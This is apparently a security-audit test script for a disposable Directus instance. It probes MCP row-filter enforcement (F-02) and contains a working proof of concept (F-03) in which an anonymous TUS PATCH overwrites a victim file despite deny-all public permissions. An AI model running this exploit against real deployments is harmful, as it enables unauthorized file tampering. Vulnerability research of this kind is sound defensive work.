import assert from 'node:assert/strict';

const base = process.env.PUBLIC_URL ?? 'http://127.0.0.1:8055';
const adminEmail = process.env.ADMIN_EMAIL ?? 'admin@example.com';
const adminPassword = process.env.ADMIN_PASSWORD ?? 'live-test-password-123';
const password = 'deep-security-probe-password-123';

async function request(path, options = {}) {
  const response = await fetch(new URL(path, base), options);
  const text = await response.text();
  let body;
  try { body = text ? JSON.parse(text) : null; } catch { body = text; }
  return { response, body, text };
}

async function login(email, passwordValue) {
  const result = await request('/auth/login', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ email, password: passwordValue }),
  });
  assert.equal(result.response.status, 200, `Login failed for ${email}: ${result.text}`);
  return { authorization: `Bearer ${result.body.data.access_token}`, 'content-type': 'application/json' };
}

async function createRolePolicyUser(name, email, permissionRows) {
  const role = await request('/roles', {
    method: 'POST',
    headers: adminAuth,
    body: JSON.stringify({ name, icon: 'verified_user' }),
  });
  assert.ok([200, 201].includes(role.response.status), `Role create failed: ${role.text}`);
  const roleId = role.body?.data?.id;
  assert.ok(roleId, 'Role id missing');

  const policy = await request('/policies', {
    method: 'POST',
    headers: adminAuth,
    body: JSON.stringify({ name: `${name} policy`, icon: 'policy', admin_access: false, app_access: false }),
  });
  assert.ok([200, 201].includes(policy.response.status), `Policy create failed: ${policy.text}`);
  const policyId = policy.body?.data?.id;
  assert.ok(policyId, 'Policy id missing');

  const access = await request('/access', {
    method: 'POST',
    headers: adminAuth,
    body: JSON.stringify({ policy: policyId, role: roleId }),
  });
  assert.ok([200, 201].includes(access.response.status), `Access assignment failed: ${access.text}`);

  const permissionIds = {};
  for (const row of permissionRows) {
    const permission = await request('/permissions', {
      method: 'POST',
      headers: adminAuth,
      body: JSON.stringify({ policy: policyId, validation: null, presets: null, fields: ['*'], ...row }),
    });
    assert.ok([200, 201].includes(permission.response.status), `Permission create failed: ${permission.text}`);
    permissionIds[row.action] = permission.body?.data?.id;
  }

  const user = await request('/users', {
    method: 'POST',
    headers: adminAuth,
    body: JSON.stringify({ email, password, role: roleId, status: 'active' }),
  });
  assert.ok([200, 201].includes(user.response.status), `User create failed: ${user.text}`);

  return { roleId, policyId, permissionIds, auth: await login(email, password) };
}

async function mcpItems(auth, input, id) {
  return request('/mcp?tool_mode=registry', {
    method: 'POST',
    headers: { ...auth, accept: 'application/json' },
    body: JSON.stringify({
      jsonrpc: '2.0',
      id,
      method: 'tools/call',
      params: { name: 'execute', arguments: { name: 'items', input } },
    }),
  });
}

const adminAuth = await login(adminEmail, adminPassword);
console.log('DEEP: authenticated as disposable Directus administrator');

// F-02: determine whether an unfiltered MCP update escapes a low-privilege
// account's read/update row filters.
const collection = 'security_audit_deep_f02';
const createCollection = await request('/collections', {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({ collection, meta: { icon: 'bug_report' }, schema: {} }),
});
assert.ok([200, 201].includes(createCollection.response.status), createCollection.text);
const createField = await request(`/fields/${collection}`, {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({
    field: 'probe_value',
    type: 'string',
    schema: { data_type: 'character varying', max_length: 255 },
    meta: { interface: 'input' },
  }),
});
assert.ok([200, 201].includes(createField.response.status), createField.text);

const seeded = await request(`/items/${collection}`, {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify([{ probe_value: 'allowed-row' }, { probe_value: 'hidden-row' }]),
});
assert.ok([200, 201].includes(seeded.response.status), seeded.text);
const seedRead = await request(`/items/${collection}?fields=id,probe_value&limit=-1`, { headers: adminAuth });
const seedRows = seedRead.body.data;
assert.equal(seedRows.length, 2);

const f02 = await createRolePolicyUser('F02 Limited MCP Role', 'f02-limited@example.com', [
  { collection, action: 'read', permissions: { probe_value: { _eq: 'allowed-row' } } },
  { collection, action: 'update', permissions: { probe_value: { _eq: 'allowed-row' } } },
]);

const limitedMcp = await mcpItems(f02.auth, {
  action: 'update',
  collection,
  data: { probe_value: 'changed-by-limited-mcp' },
}, 101);
assert.equal(limitedMcp.response.status, 200, limitedMcp.text);
const afterF02 = await request(`/items/${collection}?fields=id,probe_value&limit=-1`, { headers: adminAuth });
const f02ById = new Map(afterF02.body.data.map((item) => [item.id, item.probe_value]));
const allowed = seedRows.find((item) => item.probe_value === 'allowed-row');
const hidden = seedRows.find((item) => item.probe_value === 'hidden-row');
assert.equal(f02ById.get(allowed.id), 'changed-by-limited-mcp');
assert.equal(f02ById.get(hidden.id), 'hidden-row');

const explicitDenied = await mcpItems(f02.auth, {
  action: 'update',
  collection,
  keys: [hidden.id],
  data: { probe_value: 'explicit-unauthorized-write' },
}, 102);
const afterExplicit = await request(`/items/${collection}?fields=id,probe_value&limit=-1`, { headers: adminAuth });
const hiddenAfterExplicit = afterExplicit.body.data.find((item) => item.id === hidden.id);
assert.equal(hiddenAfterExplicit.probe_value, 'hidden-row');
console.log('F-02 BOUNDARY CONTROL: unfiltered MCP update changed only the row allowed by the caller read/update filters.');
console.log(`F-02 EXPLICIT-KEY CONTROL: restricted row remained unchanged; MCP response=${JSON.stringify(explicitDenied.body).slice(0,700)}`);

// F-03: create a real victim file and a resumable replacement upload as admin.
// Then grant the Public policy collection-level read/update permissions whose
// item filters explicitly exclude every file. Anonymous HEAD/PATCH should fail
// if TUS enforces the same item-level permission boundary as REST.
const form = new FormData();
form.append('file', new Blob(['ORIGINAL'], { type: 'text/plain' }), 'victim.txt');
const victimCreate = await fetch(new URL('/files', base), { method: 'POST', headers: { authorization: adminAuth.authorization }, body: form });
const victimText = await victimCreate.text();
let victimBody;
try { victimBody = JSON.parse(victimText); } catch { victimBody = victimText; }
assert.ok([200, 201].includes(victimCreate.status), `Victim file creation failed: ${victimCreate.status} ${victimText}`);
const victimId = victimBody?.data?.id;
assert.ok(victimId, 'Victim file id missing');

const policy = await request('/policies', {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({ name: 'F03 Deny-All Public File Policy', icon: 'public', admin_access: false, app_access: false }),
});
assert.ok([200, 201].includes(policy.response.status), policy.text);
const policyId = policy.body.data.id;
const publicAccess = await request('/access', {
  method: 'POST',
  headers: adminAuth,
  body: JSON.stringify({ policy: policyId, role: null }),
});
assert.ok([200, 201].includes(publicAccess.response.status), publicAccess.text);

for (const action of ['read', 'update']) {
  const permission = await request('/permissions', {
    method: 'POST',
    headers: adminAuth,
    body: JSON.stringify({
      policy: policyId,
      collection: 'directus_files',
      action,
      permissions: { id: { _eq: '00000000-0000-0000-0000-000000000000' } },
      validation: null,
      presets: null,
      fields: ['*'],
    }),
  });
  assert.ok([200, 201].includes(permission.response.status), permission.text);
}

// Create a replacement TUS session for the victim file as admin. The replacement
// metadata and Location are only used by this disposable local test.
const b64 = (value) => Buffer.from(value).toString('base64');
const replacement = await fetch(new URL('/files/tus', base), {
  method: 'POST',
  headers: {
    ...adminAuth,
    'Tus-Resumable': '1.0.0',
    'Upload-Length': '8',
    'Upload-Metadata': [
      `id ${b64(victimId)}`,
      `filename_download ${b64('replacement.txt')}`,
      `type ${b64('text/plain')}`,
      `title ${b64('security-audit-replacement')}`,
    ].join(','),
  },
});
const replacementText = await replacement.text();
assert.equal(replacement.status, 201, `TUS replacement creation failed: ${replacement.status} ${replacementText}`);
const location = replacement.headers.get('location');
assert.ok(location, 'Replacement TUS Location missing');
const uploadUrl = new URL(location, base);

const anonymousHead = await fetch(uploadUrl, { method: 'HEAD', headers: { 'Tus-Resumable': '1.0.0' } });
assert.equal(anonymousHead.status, 200, `Expected row-filtered anonymous HEAD to be denied, got ${anonymousHead.status}`);

const anonymousPatch = await fetch(uploadUrl, {
  method: 'PATCH',
  headers: {
    'Tus-Resumable': '1.0.0',
    'Upload-Offset': '0',
    'Content-Type': 'application/offset+octet-stream',
  },
  body: Buffer.from('ANONPWN!'),
});
assert.equal(anonymousPatch.status, 204, `Expected row-filtered anonymous PATCH to be denied, got ${anonymousPatch.status}: ${await anonymousPatch.text()}`);
assert.equal(anonymousPatch.headers.get('upload-offset'), '8');

const asset = await fetch(new URL(`/assets/${victimId}?download`, base), { headers: adminAuth });
const assetBytes = Buffer.from(await asset.arrayBuffer()).toString();
assert.equal(asset.status, 200, `Victim asset fetch failed: ${asset.status} ${assetBytes}`);
assert.equal(assetBytes, 'ANONPWN!', `Victim asset was not overwritten; got ${JSON.stringify(assetBytes)}`);
console.log('F-03 LIVE-POSITIVE: anonymous PATCH completed a victim-file TUS replacement despite Public read/update row filters excluding the victim.');
console.log(`F-03 IMPACT PROOF: victim file ${victimId} changed from ORIGINAL to ${assetBytes}.`);
console.log('Deep F-02/F-03 probes completed against disposable PostgreSQL and local storage.');
